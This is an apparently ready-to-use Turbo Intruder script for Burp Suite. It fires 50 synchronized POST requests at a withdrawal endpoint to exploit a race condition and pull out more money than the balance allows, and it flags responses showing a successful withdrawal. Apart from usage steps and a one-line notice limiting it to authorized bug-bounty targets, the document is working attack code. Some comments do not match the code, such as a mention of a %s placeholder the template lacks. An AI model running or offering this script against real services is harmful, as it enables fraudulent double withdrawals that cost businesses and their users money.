# ============================================================
#  Turbo Intruder — Race Condition Gate Script
#  ─────────────────────────────────────────────────────────
#  Paste this into Burp Suite → Turbo Intruder extension.
#
#  HOW TO USE:
#    1. Install Turbo Intruder from the BApp Store in Burp.
#    2. Intercept a withdrawal POST request in Burp Proxy.
#    3. Right-click → Extensions → Send to Turbo Intruder.
#    4. Replace the session cookie value below (YOUR_COOKIE).
#    5. Paste this entire script into the Turbo Intruder script box.
#    6. Click "Attack".
#
#  The gate() function holds all requests until they are fully
#  buffered, then releases them in one synchronized burst.
#  This is the Burp-native equivalent of the Go last-byte sync.
#
#  LEGAL NOTICE: Authorized HackerOne targets only.
# ============================================================

def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=50,   # open 50 parallel connections
        requestsPerConnection=1,
        pipeline=False,
        engine=Engine.BURP2,        # use Burp's HTTP/2 engine if available
    )

    # The %s placeholder gets replaced by the wordlist value.
    # Here we use it to inject a unique request ID for tracking.
    request_template = """POST /api/withdraw HTTP/1.1
Host: target.com
Cookie: session=YOUR_COOKIE_HERE
Content-Type: application/json
Content-Length: 16

{"amount": 100}"""

    # Queue 50 identical requests, all gated
    for i in range(50):
        engine.queue(
            request_template,
            gate='race1'    # all requests with the same gate name release together
        )

    # Open all connections and buffer requests — DO NOT send yet
    engine.openGate('race1')    # ← fires all 50 simultaneously


def handleResponse(req, interesting, status, headers, body):
    """
    Called for every response. Flag any unexpected successes.
    Turbo Intruder will highlight 'interesting' responses in the results table.
    """
    # Adjust these conditions to match your target's success response
    if status == 200:
        if any(keyword in body for keyword in ['success', 'approved', 'withdrawn', 'completed']):
            table.add(req)     # add to results table as interesting
            interesting = True

    # Always log status for analysis
    if status not in [400, 401, 403, 404, 429]:
        table.add(req)
